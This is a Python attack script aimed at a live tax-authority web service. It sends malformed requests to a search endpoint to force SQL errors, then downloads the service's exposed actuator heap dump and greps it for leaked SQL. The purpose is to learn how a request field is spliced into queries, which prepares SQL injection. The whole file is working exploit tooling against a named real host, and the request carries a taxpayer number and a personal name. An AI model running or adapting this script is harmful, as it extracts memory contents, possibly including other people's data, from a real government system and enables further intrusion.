"""Capture the actuator heap dump of ms-grp-public right after triggering SQL errors.

The 500 body of SearchDataAction is produced by ms-grp-rest and reaches
ms-grp-public as a ~20 KB string (it carries the failing SQL text).  grp-public
keeps response bodies in a Caffeine cache, so a heap dump taken while such a body
is still referenced contains the SQL that the `operation` field is spliced into.

The dump is large (~88 MB) and the download takes minutes, so the errors are fired
in a burst right before the dump is requested: the snapshot is taken when the
endpoint is invoked, not while the response streams.

Usage:
  python3 tools/grp/heap_capture.py [--out FILE] [--burst N] [--grep PATTERN]
"""
import argparse
import json
import re
import subprocess
import sys
import time

SEARCH = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"
HEAP = "https://grp.nalog.gov.by/api/grp-public/actuator/heapdump"


def fire_error():
    """Trigger one bad-SQL response so the upstream error body is resident."""
    body = json.dumps(
        {"unp": "100235551", "name": "Владимир", "operation": "ZZZZ"},
        ensure_ascii=False,
    )
    subprocess.run(
        ["curl", "-sSk", "-m", "40", "-X", "POST", "-H", "Content-Type: application/json",
         "-d", body, SEARCH],
        capture_output=True,
    )


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="/tmp/act/heap3.hprof")
    ap.add_argument("--burst", type=int, default=4)
    ap.add_argument("--grep", default="bad SQL grammar")
    args = ap.parse_args()

    for i in range(args.burst):
        fire_error()
        print(f"error {i + 1}/{args.burst} fired", flush=True)
        time.sleep(1.0)

    print("requesting heap dump ...", flush=True)
    started = time.time()
    rc = subprocess.run(
        ["curl", "-sSk", "-m", "1800", "-o", args.out, "-w", "%{http_code} %{size_download}",
         HEAP],
        capture_output=True, text=True,
    )
    print(f"heapdump: {rc.stdout.strip()} in {time.time() - started:.0f}s -> {args.out}", flush=True)

    try:
        data = open(args.out, "rb").read()
    except OSError as exc:
        print(f"cannot read dump: {exc}", file=sys.stderr)
        return 1

    print(f"dump size {len(data)}", flush=True)
    hits = list(re.finditer(args.grep.encode(), data))
    print(f"pattern {args.grep!r}: {len(hits)} hits", flush=True)

    def printable(chunk):
        return "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)

    for m in hits[:5]:
        window = printable(data[max(0, m.start() - 120):m.start() + 900])
        print(f"\n--- hit @ {m.start()}\n{window}", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
